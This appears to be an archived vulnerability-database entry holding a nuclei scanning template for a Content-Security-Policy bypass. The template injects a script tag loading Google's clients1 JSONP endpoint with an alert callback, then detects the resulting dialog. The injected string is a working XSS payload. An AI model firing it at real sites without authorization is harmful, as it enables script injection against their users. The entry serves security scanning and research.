---
title: 'google-clients1-csp-bypass: Content-Security-Policy Bypass - Google Clients1'
cve: ''
severity: 中危
type: ''
vendor: ''
product: google-clients1
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-clients1-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/cXZJa19qB0CboZBaDpsgcIpeq1F4_Ek5aUfrWIQtYF-qi4xPPztu7DoR15Co4wDbuWd5d4gfLnTSOQ8wjgaW9j0jMyY8CEkvDXLhZuQZQmg4BoF8Hcci
references:
- https://s4e.io/tools/google-clients1-content-security-policy-bypass-scanner
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-google-storage_28238
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://thehackernews.com/2020/08/chrome-csp-bypass.html
---

# google-clients1-csp-bypass: Content-Security-Policy Bypass - Google Clients1

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cXZJa19qB0CboZBaDpsgcIpeq1F4_Ek5aUfrWIQtYF-qi4xPPztu7DoR15Co4wDbuWd5d4gfLnTSOQ8wjgaW9j0jMyY8CEkvDXLhZuQZQmg4BoF8Hcci) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：google-clients1
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: google-clients1-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Clients1
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,google-clients1,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "google.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: google_clients1_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://clients1.google.com/complete/search?callback=alert&q=PIC&nolabels=t&client=youtube&ds=yt&_=1361575554883"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "google_clients1_csp_xss == true"
# digest: 490a0046304402204b0d7ecc3f7bd7fc84e6bcc2e4ffaa9afea4523be2dc309b6af3be40971e8f4102200358c903017ec2399ec90fd334aac03c662433533f3139d22402ceafba9e5862:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_google-clients1-csp-bypass-content-security-policy-bypass-google-clients1.yaml`](../../pocs/2025/2025_google-clients1-csp-bypass-content-security-policy-bypass-google-clients1.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/google-clients1-csp-bypass.yaml
- https://s4e.io/tools/google-clients1-content-security-policy-bypass-scanner
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-google-storage_28238
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://joaxcar.com/blog/2024/02/19/csp-bypass-on-portswigger-net-using-google-script-resources/
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://labs.detectify.com/how-to/using-google-analytics-for-data-extraction/
- https://thehackernews.com/2020/08/chrome-csp-bypass.html
